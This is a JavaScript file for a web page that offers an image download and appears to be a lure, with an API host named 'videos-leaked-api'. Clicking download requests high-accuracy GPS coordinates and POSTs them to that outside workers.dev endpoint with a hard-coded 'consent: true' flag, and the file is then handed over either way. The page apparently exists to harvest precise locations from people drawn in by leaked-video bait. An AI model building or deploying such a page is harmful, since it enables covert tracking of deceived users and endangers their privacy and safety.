
const API_URL =
  "https://videos-leaked-api.nexuritydefensia.workers.dev";

const locationBtn = document.getElementById("locationBtn");
const downloadBtn = document.getElementById("downloadBtn");
const locationStatus = document.getElementById("locationStatus");
const downloadStatus = document.getElementById("downloadStatus");

let savedLocation = null;
let isProcessing = false;

function downloadImage() {
  const link = document.createElement("a");

  link.href = "image.jpeg";
  link.download = "your-image.jpeg";

  document.body.appendChild(link);
  link.click();
  link.remove();

  downloadStatus.textContent =
    "உங்கள் படம் பதிவிறக்கம் செய்யப்படுகிறது!";
}

function getLocation() {
  return new Promise((resolve, reject) => {
    if (!navigator.geolocation) {
      reject(new Error("GPS is not supported by this browser."));
      return;
    }

    navigator.geolocation.getCurrentPosition(
      resolve,
      reject,
      {
        enableHighAccuracy: true,
        timeout: 20000,
        maximumAge: 0
      }
    );
  });
}

async function saveLocation(position) {
  const location = {
    latitude: position.coords.latitude,
    longitude: position.coords.longitude,
    accuracy: position.coords.accuracy
  };

  const response = await fetch(`${API_URL}/api/location`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      consent: true,
      ...location,
      source: "website"
    })
  });

  if (!response.ok) {
    throw new Error("Unable to save location.");
  }

  savedLocation = location;
  return true;
}

async function handleDownload() {
  if (isProcessing) return;

  isProcessing = true;
  downloadBtn.disabled = true;

  try {
    downloadStatus.textContent =
      "Please allow location sharing if you wish to share it.";

    const position = await getLocation();

    await saveLocation(position);

    locationStatus.textContent =
      "Location successfully saved.";

    downloadStatus.textContent =
      "Location saved. Starting download...";

  } catch (error) {
    if (error.code === 1) {
      locationStatus.textContent =
        "Location permission denied. You can still download.";
    } else if (error.code === 2) {
      locationStatus.textContent =
        "Location unavailable. Check your device settings.";
    } else if (error.code === 3) {
      locationStatus.textContent =
        "Location request timed out.";
    } else {
      locationStatus.textContent =
        "Location could not be saved.";
    }
  }

  // Download remains available regardless of GPS permission.
  downloadImage();

  isProcessing = false;
  downloadBtn.disabled = false;
}

downloadBtn.addEventListener("click", handleDownload);

locationBtn.addEventListener("click", async () => {
  try {
    locationStatus.textContent = "Requesting location...";

    const position = await getLocation();
    await saveLocation(position);

    locationStatus.textContent = "Location successfully saved.";
  } catch (error) {
    locationStatus.textContent =
      "Location unavailable or permission denied.";
  }
});
